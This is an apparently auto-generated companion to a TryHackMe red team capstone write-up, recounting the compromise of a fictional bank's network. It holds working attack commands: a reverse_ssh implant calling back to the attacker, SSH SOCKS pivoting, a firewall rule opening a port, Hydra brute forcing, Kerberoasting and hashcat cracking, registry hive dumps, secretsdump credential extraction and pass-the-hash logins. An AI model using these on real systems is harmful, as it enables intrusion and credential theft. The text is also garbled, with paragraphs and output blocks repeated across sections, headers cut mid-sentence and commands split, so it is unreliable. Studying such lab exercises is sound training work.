# Red Team Capstone Challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7687FCE4ED62EBBE`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/red-team-capstone-challenge/report.pdf
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/red-team-capstone-challenge/report.pdf
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

This report covers the complete compromise of the Reserve Bank of Trimento’s network, as part of a red team engagement. The system was compromised and proof submitted via this interface, on Try Hack Me’s platform: https://tryhackme.com/room/redteamcapstonechallenge Note, that this portal will only remain accessible during the period the network is made available for non-business users on the Try Hack Me platform.

## Concept

This report covers the complete compromise of the Reserve Bank of Trimento’s network, as part of a red team engagement. The system was compromised and proof submitted via this interface, on Try Hack Me’s platform: https://tryhackme.com/room/redteamcapstonechallenge Note, that this portal will only remain accessible during the period the network is made available for non-business users on the Try Hack Me platform.

## Objective

The objective was to penetrate the corporate network, use that to access the banking network, then finally access the internal Swift banking interface and demonstrate impact via authorising a transaction between two accounts. By doing this, The Reserve will be able to find further issues in their perimeter, and perhaps make informed decisions like separating the corporate network from their banking network for improved security.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Tooling
- Tooling (command 2)
- Tooling (command 3)
- Stage 1: OSINT of the external interfaces, and getting a foothold

## Tools

nmap, ffuf, burpsuite, wget, python, strings, file, hashcat, hydra, git, docker, impacket, evil-winrm

## Phases

### analysis: Tooling

A collection of common tools was used during this engagement. • Nmap and Rustscan were used for initial perimeter machine recon, finding the common web ports and SSH as well as the common windows ports and smtp ports of the mail server • FFuF was used to enumerate the web interfaces, finding subdirectories like the images directory on one of the sites that had files with apparent usernames, and the location of the ovpn file • Burp Suite Professional was used to access the mail server interface,

```bash
ssh-keygen -t ed25519 -P "" -f
"/root/.ssh/id_ed25519" > /dev/null
```

**Expected:** reg
...
[LONGID]
ssh -J
...
localhost:3232 [LONGID]
...
-D 9050
...
client.exe
client
...
[.21_CLIENT_ID]
...
New-NetFirewallRule -DisplayName "Required Port" -
Direction inbound -Profile Any -Action Allow -LocalPort 443 -Protocol TCP
...
.\client.exe -d
...
{target_ip}:443

### analysis: Tooling (command 2)

A collection of common tools was used during this engagement. • Nmap and Rustscan were used for initial perimeter machine recon, finding the common web ports and SSH as well as the common windows ports and smtp ports of the mail server • FFuF was used to enumerate the web interfaces, finding subdirectories like the images directory on one of the sites that had files with apparent usernames, and the location of the ovpn file • Burp Suite Professional was used to access the mail server interface,

```bash
wget -q
https://go.dev/dl/go1.18.linux-amd64.tar.gz && rm -rf /usr/local/go &&
tar -C /usr/local -xzf go1.18.linux-amd64.tar.gz && rm go1.18.linux-
amd64.tar.gz
```

**Expected:** reg
...
[LONGID]
ssh -J
...
localhost:3232 [LONGID]
...
-D 9050
...
client.exe
client
...
[.21_CLIENT_ID]
...
New-NetFirewallRule -DisplayName "Required Port" -
Direction inbound -Profile Any -Action Allow -LocalPort 443 -Protocol TCP
...
.\client.exe -d
...
{target_ip}:443

### analysis: Tooling (command 3)

A collection of common tools was used during this engagement. • Nmap and Rustscan were used for initial perimeter machine recon, finding the common web ports and SSH as well as the common windows ports and smtp ports of the mail server • FFuF was used to enumerate the web interfaces, finding subdirectories like the images directory on one of the sites that had files with apparent usernames, and the location of the ovpn file • Burp Suite Professional was used to access the mail server interface,

```bash
git clone https://github.com/NHAS/reverse_ssh
cd reverse_ssh
git checkout unstable
RSSH_HOMESERVER=[VPN_LOCAL_IP]:443 make
cd bin/
cp ~/.ssh/id_ed25519.pub authorized_keys
cp client* ~/
./server --external_address [VPN_LOCAL_IP]:443 :443 &
```

**Expected:** reg
...
[LONGID]
ssh -J
...
localhost:3232 [LONGID]
...
-D 9050
...
client.exe
client
...
[.21_CLIENT_ID]
...
New-NetFirewallRule -DisplayName "Required Port" -
Direction inbound -Profile Any -Action Allow -LocalPort 443 -Protocol TCP
...
.\client.exe -d
...
{target_ip}:443

### exploitation: Stage 1: OSINT of the external interfaces, and getting a foothold

On top of the access to the network, a and were provided. The policy stated: While the base list was a short set of strings like TheReserve, Reserve, Password etc. Additionally, the client provided guidance that only the following special characters are permitted: . Initial scanning & fingerprinting Enumerating the subnet of {target_ip}/24 using NMap (nmap -sn {target_ip}/24) discovered four live machines: • {target_ip}, the e-citizen portal which was out of scope for the engagement •

**Expected:** password_base_list.txt
password_policy.txt
...
The password policy for TheReserve is the following:
...
* At least 8 characters long
* At least 1 number
* At least 1 special character
...
!@#$%^

### analysis: {target_ip} which appeared to be a windows machine, labeled WebMail in the

initial network map provided • {target_ip}, a linux machine labeled VPN • {target_ip}, another linux machine labeled WEB For .11, .12 and .13, a Rustscan was performed. This was done using a dockerised version of rustscan: . In brief, this command will perform a rustscan to find open ports which is quick, then perform a for each target. performs a large set of checks. This identified that the WEB and VPN machines had both ports 22 and 80 open, with the VPN additionally having 1194 (the commo

```bash
docker run -it --rm --name rustscan rustscan/rustscan:latest -a [IP]
```

**Expected:** -- -A
...
mail.thereserve.loc
...
x .php
...
http://{target_ip}/FUZZ -w dirwordlist.txt
/vpn
/vpns
...
corpUsername.ovpn
...
/October/Index.php
...
@corp.thereserve.loc

### analysis: {target_ip} which appeared to be a windows machine, labeled WebMail in the (command 2)

initial network map provided • {target_ip}, a linux machine labeled VPN • {target_ip}, another linux machine labeled WEB For .11, .12 and .13, a Rustscan was performed. This was done using a dockerised version of rustscan: . In brief, this command will perform a rustscan to find open ports which is quick, then perform a for each target. performs a large set of checks. This identified that the WEB and VPN machines had both ports 22 and 80 open, with the VPN additionally having 1194 (the commo

```bash
nmap -A -p [ports] [IP]
-A
```

**Expected:** -- -A
...
mail.thereserve.loc
...
x .php
...
http://{target_ip}/FUZZ -w dirwordlist.txt
/vpn
/vpns
...
corpUsername.ovpn
...
/October/Index.php
...
@corp.thereserve.loc

### analysis: {target_ip} which appeared to be a windows machine, labeled WebMail in the (command 3)

initial network map provided • {target_ip}, a linux machine labeled VPN • {target_ip}, another linux machine labeled WEB For .11, .12 and .13, a Rustscan was performed. This was done using a dockerised version of rustscan: . In brief, this command will perform a rustscan to find open ports which is quick, then perform a for each target. performs a large set of checks. This identified that the WEB and VPN machines had both ports 22 and 80 open, with the VPN additionally having 1194 (the commo

```bash
ffuf -u
http://{target_ip}/FUZZ -H "Host: mail.thereserve.loc" -w dirwordlist.txt -
```

**Expected:** -- -A
...
mail.thereserve.loc
...
x .php
...
http://{target_ip}/FUZZ -w dirwordlist.txt
/vpn
/vpns
...
corpUsername.ovpn
...
/October/Index.php
...
@corp.thereserve.loc

### analysis: 720 lines long.

The only web interface that would be easy to brute force was the VPN portal, but this resulted in no hits. However, the tool used for brute forcing THC-Hydra is capable of attacking a number of protocols, including SMTP which was available on the WebMail server: . This fairly quickly resulted in two hits: These could be used to log in as these users in WebMail, but they had no emails or contacts to further exploit. Next, the corpUsername.ovpn file was downloaded from the VPN server. Opening this

```bash
nmap -Pn
```

**Expected:** hydra -L usernames.txt -P passwords.txt smtp://{target_ip}
...
[25][smtp] host: {target_ip} login: laura.wood@corp.thereserve.loc
password: <REDACTED_SECRET>
[25][smtp] host: {target_ip} login: mohammad.ahmed@corp.thereserve.loc
password: <REDACTED_SECRET>
...
remote 10.200.X.X 1194
...
remote {target_ip} 1194
openvpn corpUsername.ovpn &
...
ip route add {target_ip} dev tun0
ip route add {target_ip}
...
dev tun0
...
{target_ip}-22
...
3389
...
mohammad.ahmed@corp.thereserve.loc

### analysis: Stage 2: Compromising the CORP Domain

The corpUsername.ovpn only provided access to the .21 and .22 machines, which meant any further enumeration for example against the DC at .102 would be impossible as the attack machine would not be able to reach it. Furthermore, the WRK1 and WRK2 machines had Microsoft Defender active so dropping any sort of enumeration tools on them would be blocked, and there was no way to disable this as the low privilege users. To proceed, the client.exe binary from reverse_ssh was copied over to the WRK1 ma

```bash
ssh -fN -D 9050 -J localhost:443 [CLIENT_GUID]
```

### analysis: 9050 proxy.

With working Active Directory credentials, the next step taken was enumerating AD itself for any accounts that might grant higher privileges. The GetUserSPNs script from Impacket was run as so: . This provided crackable tickets for five service accounts, in the format: Taking these hashes offline and cracking them with hashcat (using a windows machine with a GPU), the command: revealed the password for the service account user . 13100 is the code for ‘Kerberos 5, etype 23, TGS- REP’ hashes. Test

```bash
$krb5tgs$23$*svcBackups$CORP.THERESERVE.LOC$corp.thereserve.loc/svcBackups*$7
3b17bc85e3........
```

**Expected:** proxychains python3.9 /opt/impacket/examples/GetUserSPNs.py -dc-
...
ip {target_ip} corp.thereserve.loc/mohammad.ahmed:[REDACTED] -request
...
svcScanning
...
proxychains evil-winrm -u
...
svcScanning -p [REDACTED] -i {target_ip}

### analysis: 9050 proxy. (command 2)

With working Active Directory credentials, the next step taken was enumerating AD itself for any accounts that might grant higher privileges. The GetUserSPNs script from Impacket was run as so: . This provided crackable tickets for five service accounts, in the format: Taking these hashes offline and cracking them with hashcat (using a windows machine with a GPU), the command: revealed the password for the service account user . 13100 is the code for ‘Kerberos 5, etype 23, TGS- REP’ hashes. Test

```bash
hashcat.exe -m 13100 .\hash .\rockyou.txt
```

**Expected:** proxychains python3.9 /opt/impacket/examples/GetUserSPNs.py -dc-
...
ip {target_ip} corp.thereserve.loc/mohammad.ahmed:[REDACTED] -request
...
svcScanning
...
proxychains evil-winrm -u
...
svcScanning -p [REDACTED] -i {target_ip}

### privilege_escalation: {target_ip} and .32 respectively. Furthermore, svcScanning had full privileges on both

machines, an effective local administrator. However, this user was unable to access the CORPDC on .102. To perform further enumeration, the sam, system and security hives were dumped from each machine. This was done with the following commands: As the connection to the server workstations was over evil-winrm, the consultant could use to copy the local file back to the attackbox. With the hives copied back, another script from impacket, secretsdump, was used to extract hashes and stored credentia

```bash
python3.9 /opt/impacket/examples/secretsdump.py -sam sam -system
```

**Expected:** reg save hklm\sam sam
reg save hklm\system system
reg save hklm\security security
...
download sam
...
system -security security local
...
.....
[*] _SC_SYNC
(Unknown User):[REDACTED]
[*] Cleaning up...
...
net user svcBackup /domain
net groups
...
svcBackup /domain
...
proxychains python3.9 /opt/impacket/examples/secretsdump.py -just-dc
...
svcbackups:[REDACTED]@{target_ip}
...
proxychains evil-winrm -u t0_josh.sutton -H [REDACTED] -i {target_ip}

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/red-team-capstone-challenge/report.pdf`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/red-team-capstone-challenge/report.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
